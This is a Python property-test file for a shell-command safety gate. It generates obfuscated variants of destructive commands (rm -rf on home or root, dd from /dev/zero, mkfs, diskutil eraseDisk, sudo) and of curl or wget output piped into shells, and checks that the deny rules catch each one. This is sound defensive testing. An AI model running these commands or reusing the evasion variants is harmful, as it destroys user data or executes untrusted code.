"""Property tests for the safety rules: generated variants of dangerous
shell lines (flag order, spacing, case, obfuscation) must hit the deny
rules, and the Full access own-delete rule must never allow a path outside
what the AI made or inside a system location."""

import os
import sys

import pytest
from hypothesis import HealthCheck, given, settings, strategies as st

from freefall.safety.gate import (
    DENY_TEXT,
    _plain_words,
    created_paths,
    is_system_path,
    normalize_for_deny,
    own_delete,
    own_delete_targets,
)

posix = pytest.mark.skipif(sys.platform == "win32", reason="POSIX shell rules")
PROPS = settings(max_examples=int(os.environ.get("FREEFALL_PROPERTY_EXAMPLES", "300")), deadline=None, suppress_health_check=[HealthCheck.function_scoped_fixture])

space = st.sampled_from([" ", "  ", "\t", "${IFS}", "$IFS"])
case = st.sampled_from([str.lower, str.upper, str.title])
prefix = st.sampled_from(["", "cd /tmp && ", "echo hi; ", "true || ", "(", "  "])
target = st.sampled_from(["/", "~", "~/Documents", "/Users/me", "*", "./build", "$HOME"])
extra_flag = st.sampled_from(["-v", "-i", "-d", "--verbose", "--one-file-system", "--no-preserve-root"])


def denied(text: str) -> bool:
    return bool(DENY_TEXT.search(normalize_for_deny(text)))


@st.composite
def rm_recursive_force(draw):
    """rm with both -r and -f, in any of the ways the shell accepts them."""
    r = draw(st.sampled_from(["r", "R"]))
    style = draw(st.sampled_from(["combined", "separate", "long", "mixed"]))
    extras = draw(st.lists(extra_flag, max_size=2))
    if style == "combined":
        letters = draw(st.permutations([r, "f"] + draw(st.lists(st.sampled_from("vid"), max_size=2))))
        flags = ["-" + "".join(letters)]
    elif style == "separate":
        flags = draw(st.permutations(["-" + r, "-f"]))
    elif style == "long":
        flags = draw(st.permutations(["--recursive", "--force"]))
    else:
        flags = draw(st.permutations(["-" + r, "--force"]))
    flags = list(flags)
    for e in extras:
        flags.insert(draw(st.integers(0, len(flags))), e)
    sep = draw(space)
    rm = draw(st.sampled_from(["rm", "r\\m", "/bin/rm", "command rm"]))
    return draw(prefix) + rm + sep + sep.join(flags) + sep + draw(target)


@PROPS
@given(rm_recursive_force())
def test_recursive_force_rm_is_always_denied(text):
    assert denied(text), text


@st.composite
def download_into_interpreter(draw):
    tool = draw(st.sampled_from(["curl", "wget", "CURL"]))
    args = draw(st.sampled_from([" -fsSL https://x.example/i.sh", " -qO- http://x.example/i", " x.example"]))
    shell = draw(st.sampled_from(["sh", "bash", "zsh", "dash", "ksh", "fish", "python3", "python3.12",
                                  "perl", "ruby", "node", "osascript", "sudo sh", "sudo bash"]))
    pipe = draw(st.sampled_from(["|", " | ", "|  "]))
    return draw(prefix) + tool + args + pipe + shell


@PROPS
@given(download_into_interpreter())
def test_download_piped_into_an_interpreter_is_denied(text):
    assert denied(text), text


@PROPS
@given(st.sampled_from(["sudo", "mkfs", "csrutil disable", "diskutil eraseDisk", "dd if=/dev/zero"]), prefix, case)
def test_privileged_and_disk_commands_are_denied(cmd, before, change):
    assert denied(before + change(cmd) + " x")


@PROPS
@given(st.text(), st.sampled_from(list(";&|<>`$(){}[]*?!~'\"\\#\n\r\t")))
def test_shell_features_never_count_as_plain_words(text, meta):
    # Any shell feature inside the line makes it "not plain": then Full
    # access never treats it as an own-file delete or as creating a file.
    assert _plain_words("rm /a" + text + meta + "b") is None


path_part = st.text(alphabet="abcXYZ._-", min_size=1, max_size=6).filter(lambda s: s not in (".", ".."))


@posix
@PROPS
@given(
    made=st.lists(st.lists(path_part, min_size=1, max_size=3), min_size=1, max_size=3),
    asked=st.lists(path_part, min_size=1, max_size=4),
    root=st.sampled_from(["HOME", "/tmp", "/", "/Library", "/usr/local", "/etc"]),
    flags=st.sampled_from(["", "-r ", "-rf ", "-f ", "-v -- "]),
)
def test_own_delete_only_removes_what_was_made(tmp_path_factory, monkeypatch, made, asked, root, flags):
    home = str(tmp_path_factory.mktemp("home"))
    monkeypatch.setenv("HOME", home)
    base = home if root == "HOME" else root
    created = {os.path.normpath(os.path.join(base, *parts)) for parts in made}
    path = os.path.normpath(os.path.join(base, *asked))
    text = f"rm {flags}{path}"
    if own_delete(text, created):
        targets = own_delete_targets(text, created)
        assert targets == [path]
        assert not is_system_path(path)
        assert any(path == c or path.startswith(c + os.sep) for c in created)


@posix
@PROPS
@given(
    parts=st.lists(path_part, min_size=1, max_size=3),
    root=st.sampled_from(["HOME", "/tmp", "/", "/Library", "/usr", "/etc", "/private/var"]),
    verb=st.sampled_from(["mkdir", "mkdir -p", "touch"]),
)
def test_created_paths_never_names_a_system_location(tmp_path_factory, monkeypatch, parts, root, verb):
    home = str(tmp_path_factory.mktemp("home"))
    monkeypatch.setenv("HOME", home)
    base = home if root == "HOME" else root
    for p in created_paths(f"{verb} {os.path.join(base, *parts)}"):
        assert os.path.isabs(p) and not is_system_path(p)
